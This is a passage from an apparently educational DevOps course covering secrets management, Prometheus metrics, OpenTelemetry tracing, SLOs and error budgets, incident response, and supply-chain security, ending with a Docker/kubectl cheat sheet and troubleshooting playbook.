> **Interactive animation:** `secrets-flow` — rendered by the page script in the HTML version.

```yaml
# ExternalSecret — safe to commit to Git; syncs real value from AWS Secrets Manager
apiVersion: external-secrets.io/v1beta1
kind: ExternalSecret
metadata:
  name: orders-db-creds
  namespace: prod
spec:
  refreshInterval: 1h
  secretStoreRef:
    name: aws-secrets-manager
    kind: ClusterSecretStore
  target:
    name: orders-db-secret
  data:
    - secretKey: DATABASE_URL
      remoteRef:
        key: prod/orders/database
        property: url
```

```bash
# Scan your Git repo for accidentally committed keys before pushing
gitleaks detect --source . --no-banner
# INF 0 leaks found
```

- **Strength — auditable access and painless rotation** Secret managers log every read, enforce IAM least privilege, and support automatic database credential rotation.
- **Weakness — leaked secrets in Git history stay forever** Deleting a secret in a follow-up commit does *not* remove it from Git history. The moment a key hits a remote repo, treat it as compromised and **rotate it immediately**.

> **Warning**
>
> **Never pass secrets as CLI arguments (`--password=xyz`) or bake them into `Dockerfile` `ENV`/`ARG`.** CLI arguments are visible to every process via `ps aux` and `/proc/<pid>/cmdline`.

**Interview question**

*A developer accidentally pushed a Stripe production secret key to a private GitHub repo, noticed 30 seconds later, and ran `git commit --amend && git push --force`. Is the key safe?*

No. Treat any secret that ever touched a remote Git server as permanently compromised: CI webhooks, GitHub's reflog/dangling commits, forks, or developer pulls may already have cached it. Immediately **revoke and rotate** the Stripe key first, then add pre-commit secret scanning (`gitleaks` / GitHub Push Protection) so it cannot happen again.

**Answer — dual-key validation during rotation**

```python
valid_keys = {"key_v1_old", "key_v2_new"}

def authenticate(token):
    return token in valid_keys

print("Old pod auth:", authenticate("key_v1_old"))   # Old pod auth: True
print("New pod auth:", authenticate("key_v2_new"))   # New pod auth: True
```

<a id="37-logs-metrics"></a>

## 37. Observability I: Structured Logging & RED/USE Metrics

- **Services** `RED (Rate, Errors, Duration)` <!-- great -->
- **Resources** `USE (Utilization, Saturation, Errors)` <!-- good -->
- **Trap** `high-cardinality metric labels` <!-- bad -->

In §15 you wrote structured JSON logs and tracked basic RED metrics. At production scale, two subtle details separate useful Prometheus metrics from broken ones:

1. **Histograms over Averages**: Never alert on *average* latency. If 99 requests take 10 ms and 1 takes 5,000 ms, the average is a deceptive 60 ms while 1% of your users are timing out. Export a **Histogram** (`http_request_duration_seconds_bucket`) so Prometheus can compute true **p95** and **p99** quantiles across all Pods (`histogram_quantile(0.99, ...)`).
2. **Cardinality discipline**: Every unique combination of metric label values creates a separate time series in Prometheus memory. Labels like `method="GET"`, `route="/orders/:id"`, and `status="200"` are bounded (tens of series). Putting raw `user_id` or unnormalized URLs (`/orders/847291`) in a metric label creates *millions* of time series and crashes your metrics server! Put high-cardinality IDs in **logs and traces**, never in metric labels.

> **Analogy** 📊
>
> **Picture it — a restaurant kitchen's ticket rail vs a daily ledger**
>
> Metrics are the ledger tallying orders by dish type (`pasta`, `salad`, `steak` — 10 rows). Putting each customer's phone number as a separate ledger column explodes the book into 100,000 pages; phone numbers belong on individual receipts (logs/traces).

> **Interactive animation:** `observability-pillars` — rendered by the page script in the HTML version.

```python
# Why p99 exposes tail latency that mean hides
latencies_ms = [12, 14, 15, 11, 13, 16, 14, 15, 12, 1850]
mean_ms = sum(latencies_ms) / len(latencies_ms)
p90_ms = sorted(latencies_ms)[int(0.9 * len(latencies_ms)) - 1]
max_ms = max(latencies_ms)

print(f"Mean: {mean_ms:.1f}ms | p90: {p90_ms}ms | Max: {max_ms}ms")
# Mean: 197.2ms | p90: 16ms | Max: 1850ms
```

```bash
# PromQL: compute p99 latency per route over the last 5 minutes
# histogram_quantile(0.99, sum by (le, route) (rate(http_request_duration_seconds_bucket[5m])))

# Scrape a local app's Prometheus /metrics endpoint
curl -s http://localhost:8000/metrics | grep "^http_requests_total" | head -3
# http_requests_total{method="GET",route="/orders/:id",status="200"} 1420
# http_requests_total{method="POST",route="/orders",status="201"} 318
# http_requests_total{method="POST",route="/orders",status="500"} 4
```

- **Strength — fast, cheap fleet-wide visibility** Bounded RED + USE metrics let you spot a degrading rollout across 200 Pods in seconds.
- **Weakness — averages and unnormalized routes lie** Forgetting to normalize `/users/12345` → `/users/:id` is the #1 cause of runaway Datadog/Prometheus bills.

> **Interview**
>
> **What interviewers probe:** "Our Datadog/Prometheus bill tripled right after your team deployed a new endpoint. What is the first thing you check?" Check for **high-cardinality metric tags/labels** — almost always someone put a `user_id`, `order_id`, `request_id`, or raw URL path containing UUIDs into a metric label.

**Interview question**

*Why can't you average the p99 latencies of 10 Pods to get the fleet-wide p99 latency?*

Percentiles are not mathematically additive or averageable! If 9 idle Pods have 1 request/sec at 10 ms p99 and 1 hot Pod has 1,000 requests/sec at 900 ms p99, averaging the ten p99s gives 99 ms when almost every real user is experiencing 900 ms. You must sum the raw **histogram buckets** across all Pods first, then compute `histogram_quantile(0.99, ...)` on the aggregated distribution.

**Answer — calculate label cardinality explosion**

```python
safe_series = 3 * 10 * 5          # 3 methods * 10 routes * 5 status codes
bad_series = safe_series * 50000  # adding 50,000 user_ids as a label!
print(f"Safe series: {safe_series} | With user_id label: {bad_series:,}")
# Safe series: 150 | With user_id label: 7,500,000
```

<a id="38-tracing-otel"></a>

## 38. Observability II: Distributed Tracing & OpenTelemetry

- **Standard** `OpenTelemetry (OTel)` <!-- great -->
- **Header** `traceparent` (W3C Trace Context) <!-- great -->
- **Sampling** `head vs tail sampling` <!-- good -->

When a checkout request hops through `gateway → orders → inventory → postgres → stripe` and takes 2.4 seconds, logs from five separate services cannot easily tell you *which hop* waited on what. **Distributed tracing** assigns one `trace_id` to the incoming request and creates a timed **span** for every network call, DB query, or queue job along the way, linked by `parent_span_id` into a waterfall flamegraph.

**OpenTelemetry (OTel)** is the vendor-neutral standard SDK and Collector protocol (`OTLP`) so you instrument your application *once* and export traces, metrics, and logs to Jaeger, Tempo, Honeycomb, or Datadog without rewriting app code. Because tracing 100% of requests at 10,000 RPS is expensive, production systems use **head sampling** (sample 1–5% at entry) or **tail sampling** in the OTel Collector (keep 100% of *errors* and *slow requests > 500 ms*, and 1% of normal fast traffic).

> **Analogy** 🛂
>
> **Picture it — a passport stamped at every border crossing**
>
> Each request carries a passport (`traceparent` HTTP header). Every service it visits stamps entry time, exit time, and outcome (`span`) so you can reconstruct the exact itinerary and see which customs desk held the traveller up for two seconds.

> **Interactive animation:** `trace-spans` — rendered by the page script in the HTML version.

```python
# W3C traceparent header: version-trace_id-parent_span_id-flags
trace_id = "4bf92f3577b34da6a3ce929d0e0e4736"
parent_span = "00f067aa0ba902b7"
traceparent = f"00-{trace_id}-{parent_span}-01"

parts = traceparent.split("-")
print("traceparent:", traceparent)
# traceparent: 00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01
print("Sampled flag:", parts[3] == "01")   # Sampled flag: True
```

- **Strength — instant N+1 query and fan-out diagnosis** Opening one slow trace immediately reveals 47 sequential SQL queries or a missing timeout on a downstream call.
- **Weakness — broken context propagation splits traces in half** If your service spawns a background thread, publishes to Kafka/SQS, or forgets to pass `traceparent` on an outbound HTTP client, the trace breaks into disconnected fragments.

> **Warning**
>
> **Inject `trace_id` into every structured JSON log line.** That single field lets you click straight from a failing log error into the full distributed waterfall trace across all microservices.

**Interview question**

*Why do high-traffic teams prefer tail-based sampling in the OpenTelemetry Collector over simple 1% head-based sampling?*

With 1% head sampling, the decision to drop a trace is made *before* you know whether the request will succeed or fail — meaning you throw away 99% of your rare 500 errors and p99 latency spikes! Tail-based sampling buffers spans briefly in the Collector, keeps **100% of traces containing an error or high latency**, and samples only the boring `200 OK` fast traces down to 1%.

**Answer — tail-sampling filter rule in Python**

```python
def keep_trace(trace):
    if trace["has_error"] or trace["duration_ms"] > 500:
        return True
    return trace["id"] % 100 == 0  # 1% of healthy fast traces

samples = [
    {"id": 17, "has_error": True, "duration_ms": 40},
    {"id": 18, "has_error": False, "duration_ms": 820},
    {"id": 19, "has_error": False, "duration_ms": 35},
]
for t in samples:
    print(f"Trace {t['id']} -> keep={keep_trace(t)}")
# Trace 17 -> keep=True
# Trace 18 -> keep=True
# Trace 19 -> keep=False
```

<a id="39-slos-alerting"></a>

## 39. SLIs, SLOs, Error Budgets & Burn-Rate Alerting

- **SLI** `measured user-facing ratio` <!-- great -->
- **SLO** `target (e.g. 99.9% over 30d)` <!-- great -->
- **Error budget** `100% - SLO (43.2 min/mo)` <!-- good -->
- **Alert rule** `page on symptoms, not CPU` <!-- great -->

100% reliability is the wrong target for almost every software product — chasing the last 0.001% freezes feature delivery and costs 10x more infrastructure. Site Reliability Engineering (SRE) replaces vague "keep it up" goals with three concrete numbers:

1. **SLI (Service Level Indicator)**: The user-facing ratio you measure (e.g., `good_requests / total_requests`, where "good" means non-5xx and `< 300 ms`).
2. **SLO (Service Level Objective)**: Your internal reliability target over a rolling window (e.g., `99.9%` over 30 days).
3. **Error Budget**: `100% - SLO` (`0.1%` = **43.2 minutes** of full downtime per 30 days). While you have budget left, ship features rapidly; if an outage burns through your budget, pause risky launches and invest in reliability until the budget recovers.

Alert on **SLO burn rate** (symptoms users feel), not raw infrastructure causes ("CPU > 80%"): if you are burning 14.4x your monthly error budget over 1 hour (2% of the entire month gone in 60 minutes), page the on-call engineer immediately; if CPU is 85% while latency and error rate are normal, nobody should wake up at 3 AM.

> **Analogy** 💳
>
> **Picture it — a monthly spending budget**
>
> Your SLO is your savings goal; your error budget is the monthly allowance you are *allowed* to spend on experiments, deploys, and minor hiccups. A burn-rate alert is your bank texting you: "At this rate, you'll spend your entire month's budget before lunch."

> **Interactive animation:** `error-budget` — rendered by the page script in the HTML version.

```python
# Compute 30-day error budget in minutes for common SLO tiers
days_30_mins = 30 * 24 * 60
for slo in (99.0, 99.9, 99.95, 99.99):
    budget_mins = days_30_mins * (1 - slo / 100)
    print(f"SLO {slo:>6.2f}% -> error budget = {budget_mins:>6.2f} min / 30d")
# SLO  99.00% -> error budget = 432.00 min / 30d
# SLO  99.90% -> error budget =  43.20 min / 30d
# SLO  99.95% -> error budget =  21.60 min / 30d
# SLO  99.99% -> error budget =   4.32 min / 30d
```

- **Strength — ends alert fatigue and aligns product with engineering** Product managers and engineers share one objective currency for deciding when to ship fast vs harden systems.
- **Weakness — requires clean user-facing SLIs** Measuring only load-balancer 200s misses silent failures where a page returns `200 OK` with an empty JSON body.

> **Warning**
>
> **Every single paging alert must be actionable and linked to a runbook.** If an alert fires three times in a week and the engineer just clicks "Acknowledge" and goes back to sleep, delete or tune the alert — noisy alerts guarantee a real outage gets ignored.

**Interview question**

*What is the difference between an SLO and an SLA, and why should your internal SLO always be stricter than your external SLA?*

An **SLA (Service Level Agreement)** is a legal/business contract with customers that carries financial penalties (refunds/credits) if breached — e.g., `99.9%`. Your internal **SLO** should be stricter (e.g., `99.95%`) so your engineering team gets warned and fixes degradation *before* you ever breach customer contracts or owe refunds.

**Answer — evaluate multi-window burn-rate alert**

```python
slo = 0.999
allowed_err = 1 - slo  # 0.001
current_1h_err = 0.015
burn_rate = current_1h_err / allowed_err
print(f"Burn rate: {burn_rate:.1f}x -> page={burn_rate >= 14.4}")
# Burn rate: 15.0x -> page=True
```

<a id="40-incidents-postmortems"></a>

## 40. Incident Response, Runbooks & Blameless Postmortems

- **Priority #1** `mitigate first, root-cause later` <!-- great -->
- **Roles** `Incident Commander + Comms + Ops` <!-- good -->
- **Postmortem** `blameless, systemic action items` <!-- great -->

Every production system eventually breaks. Great engineering teams are defined not by zero incidents, but by how calmly they **mitigate** and how permanently they **learn**:

1. **Mitigate first, debug second**: If a deploy started 5 minutes before 500s spiked, **roll back immediately** (`kubectl rollout undo` / `git revert` / flip feature flag) *before* spending 40 minutes reading stack traces while customers are down. Capture a heap dump or logs first if needed, then restore service.
2. **Clear roles for serious incidents**: One **Incident Commander (IC)** coordinates and keeps everyone focused; one **Comms Lead** updates status pages and stakeholders every 15 minutes so engineers aren't interrupted on Slack.
3. **Blameless postmortems**: Never write "Jane forgot to run the migration" as a root cause — humans always make mistakes. Ask *"Why did our system allow one human typo to cause an outage?"* and produce concrete systemic fixes (CI checks, guardrails, automated rollbacks, runbook updates).

> **Analogy** ✈️
>
> **Picture it — aviation safety investigations**
>
> Airlines don't achieve extraordinary safety by punishing pilots who make errors; they investigate *why* two cockpit switches looked identical, redesign the cockpit so the mistake becomes impossible, and share the lesson with every pilot.

> **Interactive animation:** `incident-timeline` — rendered by the page script in the HTML version.

```python
# Track incident MTTD (detect) and MTTR (mitigate/restore)
timeline_mins = {"started": 0, "detected": 4, "mitigated": 19, "resolved": 42}
mttd = timeline_mins["detected"] - timeline_mins["started"]
mttr = timeline_mins["mitigated"] - timeline_mins["started"]
print(f"MTTD: {mttd}m | MTTR (user impact): {mttr}m")
# MTTD: 4m | MTTR (user impact): 19m
```

- **Strength — psychological safety accelerates recovery** When engineers know they won't be blamed for breaking prod, they escalate immediately instead of hiding a mistake for 30 minutes trying to silently fix it.
- **Weakness — postmortems without tracked owners become fiction** Action items sitting in a Google Doc never get done; file them directly in your sprint tracker with an owner and due date.

> **Warning**
>
> **Never write "Be more careful next time" as a postmortem action item.** "Be more careful" is not an engineering control — add a linter rule, a CI gate, a `prevent_destroy` guardrail, or a canary check instead.

**Interview question**

*At 2:14 PM you deploy v2.8.0 of `checkout-api`. At 2:18 PM your SLO burn-rate alert fires: 5xx rate jumped from 0.05% to 8%. Walk through your first 5 minutes.*

1. **Minute 0–1**: Declare an incident in the team channel, acknowledge the page, and check recent deploys/config changes (v2.8.0 just landed 4 minutes ago).
2. **Minute 1–3**: **Mitigate immediately** — roll back to v2.7.9 (`kubectl rollout undo` or GitOps `git revert`) or flip the release feature flag off.
3. **Minute 3–5**: Watch the 5xx dashboard return to baseline (`0.05%`), post an all-clear status update, and *only now* inspect the captured logs/traces from v2.8.0 to find the root cause and write a regression test.

**Answer — score postmortem action items for systemic quality**

```python
actions = [
    ("Remind devs to check Terraform plan", False),
    ("Add CI check failing PR if plan contains -/+ on aws_db_instance", True),
    ("Add prevent_destroy = true lifecycle block to prod RDS", True),
]
for item, systemic in actions:
    print(f"[{'SYSTEMIC' if systemic else 'WEAK    '}] {item}")
# [WEAK    ] Remind devs to check Terraform plan
# [SYSTEMIC] Add CI check failing PR if plan contains -/+ on aws_db_instance
# [SYSTEMIC] Add prevent_destroy = true lifecycle block to prod RDS
```

<a id="41-supply-chain-security"></a>

## 41. DevSecOps & Supply-Chain Security

- **SCA** `scan lockfiles & images (Trivy / Dependabot)` <!-- great -->
- **SBOM** `CycloneDX / SPDX bill of materials` <!-- good -->
- **Signing** `Cosign keyless OIDC image signatures` <!-- great -->

Your application's own source code is typically only 5–15% of what ships inside your container — the other 85–95% is open-source libraries, transitive dependencies, and OS base packages. **Supply-chain security** ("shifting security left" into CI) ensures you know *what* is inside every image and can prove *who* built it:

1. **Automated vulnerability scanning (SCA + Container Scan)**: Run `trivy` or `grype` in CI against lockfiles and built container images, failing builds on exploitable `CRITICAL` CVEs, and automate weekly dependency updates with Renovate/Dependabot.
2. **SBOM (Software Bill of Materials)**: Generate an inventory (`syft`) of every package and version inside each built image so when the next Log4Shell or XZ-style zero-day hits, you can query in 10 seconds which services are affected.
3. **Cryptographic image signing & admission control**: Sign every image digest in CI using **Sigstore Cosign** (keyless via GitHub OIDC) and configure Kubernetes admission control (Kyverno or OPA Gatekeeper) to reject any unsigned image or `:latest` tag from ever running in production.

> **Analogy** 💊
>
> **Picture it — tamper-evident seals and ingredient labels on medicine**
>
> The **SBOM** is the full ingredients list so you immediately know if a recalled ingredient is inside. The **Cosign signature** is the tamper-evident seal proving the bottle came straight from your verified factory (CI on `main`), not a stranger's garage.

> **Interactive animation:** `supply-chain` — rendered by the page script in the HTML version.

```bash
# 1. Generate an SPDX Software Bill of Materials (SBOM) for your image
syft ghcr.io/acme/orders@sha256:7d3e9f8c... -o spdx-json > sbom.spdx.json
# ✔ Indexed image (148 packages cataloged)

# 2. Sign the image digest keyless using CI's OIDC identity
cosign sign --yes ghcr.io/acme/orders@sha256:7d3e9f8c...
# Pushing signature to: ghcr.io/acme/orders

# 3. Verify signature before deploying (or automatically via Kyverno in Kubernetes)
cosign verify ghcr.io/acme/orders@sha256:7d3e9f8c... \
  --certificate-identity-regexp="https://github.com/acme/orders/.*" \
  --certificate-oidc-issuer="https://token.actions.githubusercontent.com"
# Verification for ghcr.io/acme/orders@sha256:7d3e9f8c... -- OK
```

- **Strength — blocks compromised or rogue images at the cluster gate** Even if someone gains registry push access, Kubernetes refuses to schedule an image that wasn't built and signed by your verified `main` CI workflow.
- **Weakness — CVE alert fatigue if you block on unfixable low-severity issues** Blocking PRs on `LOW`/`MEDIUM` CVEs with no upstream patch stalls engineering; fail CI only on `CRITICAL`/`HIGH` CVEs with a known fix (`--ignore-unfixed`), and use slim/distroless images to eliminate 90% of OS CVEs upfront.

> **Warning**
>
> **Always sign the immutable `@sha256:...` digest, never a mutable tag like `:1.4.2`.** Signing a tag does not stop an attacker from moving the tag to a malicious image.

**Interview question**

*A new critical CVE (`CVE-2026-9999`) is announced in `openssl 3.0.12`. How does an organization with SBOMs and slim containers respond in 5 minutes vs one without?*

With SBOMs stored per deployed image digest, you query your SBOM index for `openssl==3.0.12`, get the exact list of affected services in seconds, bump the base image in their Dockerfiles, and let CI rebuild, re-scan, sign, and roll out cleanly. Without SBOMs, engineers have to manually inspect 40 repositories and SSH/exec into clusters guessing which containers include OpenSSL.

**Answer — query an SBOM inventory for a vulnerable package**

```python
sbom = [
    {"service": "orders", "packages": {"openssl": "3.0.12", "fastapi": "0.115.6"}},
    {"service": "billing", "packages": {"openssl": "3.0.15", "fastapi": "0.115.6"}},
    {"service": "gateway", "packages": {"openssl": "3.0.12", "uvicorn": "0.32.0"}},
]
affected = [s["service"] for s in sbom if s["packages"].get("openssl") == "3.0.12"]
print("Affected services:", affected)   # Affected services: ['orders', 'gateway']
```

<a id="unit-9"></a>

## Unit 9 — Reference & Playbook

A one-screen developer cheat sheet, a symptom-to-solution troubleshooting playbook, and official references for going deeper.

<a id="42-cheat-sheet"></a>

## 42. DevOps, Docker & Kubernetes Cheat Sheet

### Everyday Docker commands

```bash
# Build cleanly with multi-stage target and BuildKit secret
docker build --secret id=npmrc,src=$HOME/.npmrc -t acme/api:dev .

# Run interactively, publish port, auto-remove on exit
docker run --rm -p 8080:8000 --env-file .env acme/api:dev

# Start/stop local multi-service stack with live rebuild
docker compose up -d --build
docker compose logs -f api
docker compose down          # keeps named volumes; add -v to wipe DB

# Inspect exit code and OOM status of a stopped container
docker inspect api --format 'exit={{.State.ExitCode}} oom={{.State.OOMKilled}}'
# exit=137 oom=true
```

### Everyday `kubectl` commands

```bash
# 1. Check pod health, restarts, and readiness
kubectl get pods -n prod -o wide

# 2. Inspect events, probes, resource limits, and Last State exit code
kubectl describe pod <pod> -n prod

# 3. Tail current logs or inspect the PREVIOUS crashed container
kubectl logs <pod> -n prod -f --tail=100
kubectl logs <pod> -n prod --previous

# 4. Verify Service matched Ready pods (non-empty Endpoints)
kubectl get endpoints <service> -n prod

# 5. Forward a Pod or Service directly to localhost for debugging
kubectl port-forward svc/orders-api 8080:80 -n prod

# 6. Watch a rollout or instantly roll back to the previous revision
kubectl rollout status deployment/orders-api -n prod
kubectl rollout undo deployment/orders-api -n prod
```

### Exit codes & production defaults to memorise

1. **Exit `0`**: Clean shutdown (app handled `SIGTERM` and exited gracefully).
2. **Exit `1`**: Application startup or runtime crash — read `kubectl logs --previous`.
3. **Exit `126` / `127`**: Command not executable or not found in container `$PATH`.
4. **Exit `137`**: `SIGKILL` (`128 + 9`) — either **OOMKilled** (exceeded `limits.memory`) or ignored `SIGTERM` past `terminationGracePeriodSeconds`.
5. **Exit `143`**: `SIGTERM` (`128 + 15`) — container was stopped by Kubernetes/Docker cleanly.
6. **Production Pod defaults**: Always set `runAsNonRoot: true`, `readOnlyRootFilesystem: true` (plus `/tmp` `emptyDir`), `capabilities.drop: ["ALL"]`, separate `/healthz` and `/readyz` probes, CPU `requests` (often without tight CPU `limits`), memory `requests` + `limits`, a 5s `preStop` hook, a `PodDisruptionBudget`, and `@sha256:...` pinned image digests.

<a id="43-decision-playbook"></a>

## 43. Pattern-Recognition & Troubleshooting Playbook

When you see a symptom or design question, reach for the matching mechanism:

1. **Docker rebuild takes minutes after editing 1 line of app code** → You put `COPY . .` before `RUN pip install` / `npm ci` (§5). Copy lockfiles first, install, then copy source, and add `.dockerignore`.
2. **Container starts fine locally, but `curl localhost:8000` resets or hangs** → App bound to `127.0.0.1` instead of `0.0.0.0` inside the container (§7).
3. **`docker stop` hangs 10s / K8s deploys drop requests with 502s** → Shell-form `CMD` swallows `SIGTERM`, missing `SIGTERM` handler in app code, or missing 5s `preStop` sleep (§8, §22).
4. **Pod stuck in `Pending`** → Run `kubectl describe pod`: usually oversized `resources.requests`, single-AZ `PVC` affinity conflict, or taint/affinity mismatch (§14, §25).
5. **Pod in `CrashLoopBackOff` with Exit `137`** → Check `OOMKilled: true` in `kubectl describe pod`; profile memory leak or raise `limits.memory` (§11, §17).
6. **Pod `Running` (`0/1 Ready`) and Ingress returns `503`** → `readinessProbe` is failing or `Service` selector labels don't match Pod labels (`kubectl get endpoints` is empty) (§11, §12, §14).
7. **p99 latency spikes even though average CPU is 25%** → Tight Kubernetes `limits.cpu` causing Linux CFS 100 ms quota throttling on multi-threaded bursts (§18).
8. **gRPC backend scaled to 10 Pods but 100% of traffic hits 1 Pod** → Kubernetes `ClusterIP` balances L4 TCP connections, not L7 HTTP/2 streams (§24). Use L7 load balancing or client-side balancing on a headless Service.
9. **Need to rename or drop a production database column with zero downtime** → Never `RENAME`/`DROP` in one deploy; use 3-phase **Expand → Backfill → Contract** with `SET lock_timeout = '2s'` and `CREATE INDEX CONCURRENTLY` (§35).
10. **Need to ship incomplete feature code safely every day** → Merge to `main` behind a deterministic **feature flag** instead of holding a 3-week branch (§2, §34).
11. **Need to rotate a production API key or DB password without errors** → Dual-active rotation: issue v2 alongside v1 → roll Pods to v2 → confirm zero v1 traffic → revoke v1 (§36).
12. **Metrics bill exploded after adding a new endpoint** → High-cardinality label (`user_id`, raw UUID URL path) attached to a Prometheus/Datadog metric (§37). Normalize routes and move IDs to logs/traces.

<a id="44-where-to-go-next"></a>

## 44. Where to Go Next

1. [DevOps Course Catalog](devops-courses.html) — return to the TechToday DevOps hub.
2. [Kubernetes Official Documentation](https://kubernetes.io/docs/concepts/) — authoritative reference for workloads, networking, probes, and security contexts.
3. [Docker Build Best Practices](https://docs.docker.com/build/building/best-practices/) — BuildKit caches, multi-stage builds, and secret mounts straight from Docker.
4. [OpenTelemetry Documentation](https://opentelemetry.io/docs/) — language SDKs and Collector guides for traces, metrics, and structured logs.
5. [Google SRE Book (Free Online)](https://sre.google/sre-book/table-of-contents/) — the original reference on SLIs, SLOs, error budgets, and blameless postmortems.
